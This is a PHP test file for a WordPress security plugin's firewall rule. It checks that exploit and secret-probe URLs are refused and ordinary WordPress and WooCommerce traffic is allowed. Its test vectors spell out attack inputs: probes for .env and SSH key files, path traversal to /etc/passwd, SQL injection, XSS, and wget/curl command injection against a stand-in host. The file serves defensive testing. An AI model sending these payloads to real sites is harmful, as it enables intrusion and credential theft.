<?php

declare(strict_types=1);

/**
 * Firewall rule: exploit and secret-probe URLs are refused, ordinary
 * WordPress and WooCommerce traffic never is.
 *
 * Run: php tests/run.php
 */

if (!defined('ABSPATH')) {
    define('ABSPATH', '/tmp/');
}
if (!function_exists('__')) {
    function __(string $text, string $domain = 'default'): string // phpcs:ignore
    {
        return $text;
    }
}
require_once dirname(__DIR__) . '/sdk/src/Rules/RuleInterface.php';
require_once dirname(__DIR__) . '/sdk/src/Rules/RuleResult.php';
require_once dirname(__DIR__) . '/sdk/src/Rules/RuleContext.php';
require_once dirname(__DIR__) . '/sdk/src/Rules/FirewallRule.php';
require_once dirname(__DIR__) . '/includes/class-webdecoy-firewall-settings.php';

use WebDecoy\Rules\FirewallRule;

$t = ['TestRunner', 'test'];
$same = ['TestRunner', 'assertSame'];
$true = ['TestRunner', 'assertTrue'];

/** Group that catches a URI, or '' when none does. */
function fw(string $uri, ?array $groups = null): string
{
    $hit = FirewallRule::inspect($uri, $groups);
    return $hit === null ? '' : $hit['group'];
}

echo "\nFirewall: probes seen by WebDecoy sensors are refused\n";

$t('secret and credential files, in every disguise', function () use ($same) {
    foreach ([
        '/.env', '/.env.local', '/.env.production', '/.env.bak', '/.env~', '/.env.swp', '/.env.php',
        '/api/.env', '/backend/.env', '/var/www/html/.env', '/files../.env', '/%2eenv', '/api%2f.env',
        '/%252eenv', '/.git/config', '/.git/HEAD', '/.git/logs/head', '/.svn/wc.db', '/.git-credentials',
        '/.aws/credentials', '/.ssh/id_rsa', '/.docker/config.json', '/.config/gcloud/application_default_credentials.json',
        '/.npmrc', '/.htpasswd', '/.DS_Store', '/.vscode/sftp.json', '/rclone.conf', '/.github/workflows/deploy.yml',
        '/docker-compose.yml', '/secrets.yml', '/credentials.json', '/service-account.json', '/firebase-adminsdk.json',
    ] as $uri) {
        $same('secret_files', fw($uri), $uri);
    }
});

$t('configuration backups, dumps and logs', function () use ($same) {
    foreach (['/wp-config.php', '/wp-config.php.bak', '/wp-config.php~', '/wp-config.old', '/backup.sql', '/db/dump.sql.gz',
        '/backup.zip', '/public_html.tar.gz', '/wp-content/debug.log', '/storage/logs/laravel.log'] as $uri) {
        $same('backups_and_logs', fw($uri), $uri);
    }
});

$t('information pages, shells and exploit endpoints', function () use ($same, $true) {
    foreach (['/phpinfo.php', '/info.php', '/_profiler/phpinfo', '/server-status', '/admin/phpinfo.php'] as $uri) {
        $same('info_disclosure', fw($uri), $uri);
    }
    foreach (['/wso.php', '/alfacgiapi/perl.alfa', '/images/images/cache.php', '//images/images/images/cache.php',
        '/wp-content/uploads/2026/01/x.php', '/wp-content/uploads/shell.PHTML', '/actuator/env', '/_ignition/execute-solution',
        '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/@fs/root/.aws/credentials', '/@id/__vite-browser-external',
        '/cgi-bin/luci', '/this_is_a_new_hello_world.php'] as $uri) {
        $true(fw($uri) !== '', $uri);
    }
});

$t('traversal, file inclusion and metadata requests, in path or query', function () use ($same, $true) {
    foreach (['/static/../../etc/passwd', '/download?file=../../wp-config.php', '/?page=%2e%2e%2f%2e%2e%2fetc%2fpasswd',
        '/?f=..%5c..%5cwindows%5cwin.ini', '/?inc=php://filter/convert.base64-encode/resource=index', '/?p=/proc/self/environ',
        '/?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F', '/?q=a%00b', '/@fs/..%252f..%252froot/.env',
        '/document.php?modulepart=x&file=../conf/conf.php', '/laravel../config/database.php', '/..%c0%af..%c0%af..%c0%afetc/passwd'] as $uri) {
        $true(fw($uri) !== '', $uri);
    }
    $same('path_traversal', fw('/?url=http://169.254.169.254/latest/meta-data/iam/'), 'cloud metadata SSRF');
});

$t('SQL injection in the query string', function () use ($same) {
    foreach ([
        '/?id=1 UNION SELECT user_login,user_pass FROM wp_users',
        '/?id=1+union+all+select+1,2,3',
        '/?id=1/**/UNION/**/SELECT/**/1',
        '/?id=1%20UnIoN%20SeLeCt%20null',
        "/?id=1' AND SLEEP(5)-- -",
        "/?id=1 or sleep(5)",
        '/?id=(select(0)from(select(sleep(10)))v)',
        "/?id=1';waitfor delay '0:0:5'--",
        '/?cat=1 and extractvalue(1,concat(0x7e,version()))',
        '/?q=select table_name from information_schema.tables',
        "/?user=admin' or '1'='1",
        "/?id=1' or 1=1-- ",
        '/?id=1;DROP TABLE wp_users',
    ] as $uri) {
        $same('sql_injection', fw($uri), $uri);
    }
});

$t('script and command injection in the query string', function () use ($same) {
    foreach ([
        '/?s=<script>alert(1)</script>', '/?s=%3Cscript%3Ealert(1)%3C/script%3E', '/?q=<svg/onload=alert(1)>',
        '/?q="><img src=x onerror=alert(1)>', '/?r=javascript:alert(document.cookie)', '/?x=${jndi:ldap://x.example/a}',
        '/?cmd=;wget http://x.example/a.sh', '/?h=1|curl -s http://x.example', '/?c=$(whoami)', "/?code=eval('phpinfo();')",
        "/?x=system('id')", '/?p=base64_decode($_POST[x])',
    ] as $uri) {
        $same('script_injection', fw($uri), $uri);
    }
});

echo "\nFirewall: ordinary traffic is never refused\n";

$t('WordPress, WooCommerce and common plugin URLs', function () use ($same) {
    foreach ([
        '/', '/about/', '/blog/how-to-use-git/', '/2026/12/18/environment-tips/', '/sql-tutorial/', '/info/', '/environment/',
        '/.well-known/acme-challenge/abc123', '/.well-known/security.txt', '/.well-known/apple-app-site-association',
        '/wp-login.php', '/wp-login.php?action=lostpassword&redirect_to=https%3A%2F%2Fexample.com%2Fwp-admin%2F',
        '/wp-json/wp/v2/posts?per_page=10&_fields=id,title', '/wp-json/wc/store/v1/cart', '/?rest_route=/wp/v2/pages',
        '/wp-json/oembed/1.0/embed?url=https://example.com/post/', '/xmlrpc.php', '/wp-cron.php?doing_wp_cron=1734512345.1234',
        '/feed/', '/sitemap_index.xml', '/robots.txt', '/llms.txt', '/favicon.ico',
        '/wp-content/uploads/2026/01/photo.jpg', '/wp-content/uploads/2026/01/report.pdf', '/wp-content/uploads/backup-guide.png',
        '/wp-content/plugins/woocommerce/assets/js/frontend/cart.min.js?ver=9.4.0', '/wp-content/themes/x/style.css?ver=1.0',
        '/wp-content/plugins/w3-total-cache/pub/cache.php', '/wp-content/plugins/x/config.json', '/wp-content/plugins/x/assets/settings.json',
        '/wp-includes/js/jquery/jquery.min.js', '/wp-admin/admin-ajax.php?action=heartbeat',
        '/shop/?orderby=price-desc&filter_color=blue', '/?add-to-cart=123&quantity=2', '/?wc-ajax=update_order_review',
        '/product/union-jack-mug/', '/product/select-a-size-shirt/?attribute_pa_size=xl',
        '/?s=union+station', '/?s=select+a+size', '/?s=how+to+sleep+(10+tips)', '/?s=operating+system(s)+explained',
        '/?s=javascript%3A+the+good+parts', '/?s=git+checkout+..%2Fmain', '/?s=it%27s+or+nothing', '/?s=1%3D1+meaning',
        '/?s=drop+table+tennis', '/?s=eval+function+php', '/?s=what+is+%3Cdiv%3E', "/?s=rock+'n'+roll+and+1",
        '/?utm_source=newsletter&utm_medium=email&utm_campaign=dec&fbclid=IwAR0abc&gclid=Cj0KCQ',
        '/?p=123&preview=true&_wpnonce=abc123', '/?replytocom=55#respond', '/?elementor-preview=42&ver=1734512345',
        '/?fields=name|id|email', '/?filter=a;b;c', '/?redirect=https://example.com/thanks/', '/?ref=https://news.ycombinator.com',
        '/page/2/?amp=1', '/?wc-api=wc_stripe', '/checkout/order-received/123/?key=wc_order_abc',
        '/?s=information+schema+design',
        '/wp-content/plugins/acme/assets/sa.json', '/wp-content/themes/x/env.json', '/wp-content/plugins/x/credentials.json',
        '/blog/see-bots-ai.../', '/blog/wtf-are-ab...lms-explained/', '/?s=wait...+what',
    ] as $uri) {
        $same('', fw($uri), $uri);
    }
});

echo "\nFirewall: rule and settings\n";

$t('the rule reads the raw URI, honours groups and dry run', function () use ($same, $true) {
    $ctx = new \WebDecoy\Rules\RuleContext('203.0.113.7', '/sanitized-path', 'GET', 'x', [], null, null);
    $rule = new FirewallRule(['rawUri' => '/%2e%2e/%2e%2e/etc/passwd']);
    $result = $rule->evaluate($ctx);
    $same(\WebDecoy\Rules\RuleResult::DENY, $result->action, 'raw URI refused even though the sanitized path is clean');
    $same('firewall', $result->rule, 'rule name');
    $same('path_traversal', $result->metadata['firewall_group'] ?? null, 'group recorded for the Detections page');
    $same('path', $result->metadata['firewall_where'] ?? null, 'path match');
    $q = (new FirewallRule(['rawUri' => '/?zqmarker=1 union select 1']))->evaluate($ctx);
    $same('query', $q->metadata['firewall_where'] ?? null, 'query match is labelled');
    $same(false, strpos(json_encode($q->metadata) . $q->reason, 'zqmarker') !== false, 'query payload is not recorded');
    $same(\WebDecoy\Rules\RuleResult::ALLOW, (new FirewallRule(['rawUri' => '/.env', 'groups' => ['sql_injection']]))->evaluate($ctx)->action, 'switched-off group');
    $same(\WebDecoy\Rules\RuleResult::ALLOW, (new FirewallRule(['rawUri' => '/.env', 'dryRun' => true]))->evaluate($ctx)->action, 'dry run records only');
    $same(\WebDecoy\Rules\RuleResult::ALLOW, (new FirewallRule(['rawUri' => '/about/']))->evaluate($ctx)->action, 'ordinary page');
    $true(strlen((string) (FirewallRule::inspect('/.env' . str_repeat('a', 500))['path'] ?? '')) <= 200, 'recorded path is bounded');
});

$t('stored settings keep the exceptions, so new groups apply on upgrade', function () use ($same) {
    $all = WebDecoy_Firewall_Settings::all();
    $same($all, WebDecoy_Firewall_Settings::active_groups([]), 'nothing switched off');
    $same(array_values(array_diff($all, ['sql_injection'])), WebDecoy_Firewall_Settings::active_groups(['sql_injection', 'bogus']), 'unknown keys ignored');
    $same(['sql_injection'], WebDecoy_Firewall_Settings::disabled_from_enabled(array_values(array_diff($all, ['sql_injection']))), 'form to exceptions');
    $same($all, WebDecoy_Firewall_Settings::disabled_from_enabled([]), 'every box unticked');
    foreach ($all as $group) {
        $same(true, WebDecoy_Firewall_Settings::label($group) !== $group, "label for {$group}");
    }
});

$t('wiring: off for upgrades, on for new installs, editors exempt, raw URI passed', function () use ($true) {
    $root = dirname(__DIR__);
    $main = (string) file_get_contents($root . '/webdecoy.php');
    $true(strpos($main, "'firewall_enabled' => false,") !== false, 'upgraded sites keep it off');
    $true(strpos((string) file_get_contents($root . '/includes/class-webdecoy-activator.php'), "'firewall_enabled' => true,") !== false, 'new installs turn it on');
    $true(strpos($main, "!empty(\$this->options['firewall_enabled']) && !current_user_can('edit_posts')") !== false, 'editors and administrators exempt');
    $true(strpos($main, "'rawUri' => \$this->raw_request_uri(),") !== false, 'matches the unsanitized URI');
    $engine = substr($main, strpos($main, 'private function build_rule_engine('), 6000);
    $true(strpos($engine, 'TripwireRule') < strpos($engine, 'FirewallRule'), 'tripwires record their own hits first');
    $true(strpos($main, "src/Rules/FirewallRule.php") !== false, 'loaded with the SDK');
});

echo "\nFirewall: vectors shared with @webdecoy/node exploitPaths()\n";

$t('the path groups agree with the Node SDK on every shared vector', function () use ($same) {
    $vectors = json_decode((string) file_get_contents(__DIR__ . '/exploit-path-vectors.json'), true);
    $groups = ['secret_files', 'backups_and_logs', 'exploit_paths'];
    foreach ($vectors['hits'] as $group => $uris) {
        foreach ($uris as $uri) {
            $same($group, fw($uri, $groups), $uri);
        }
    }
    foreach ($vectors['misses'] as $uri) {
        $same('', fw($uri, $groups), $uri);
    }
});
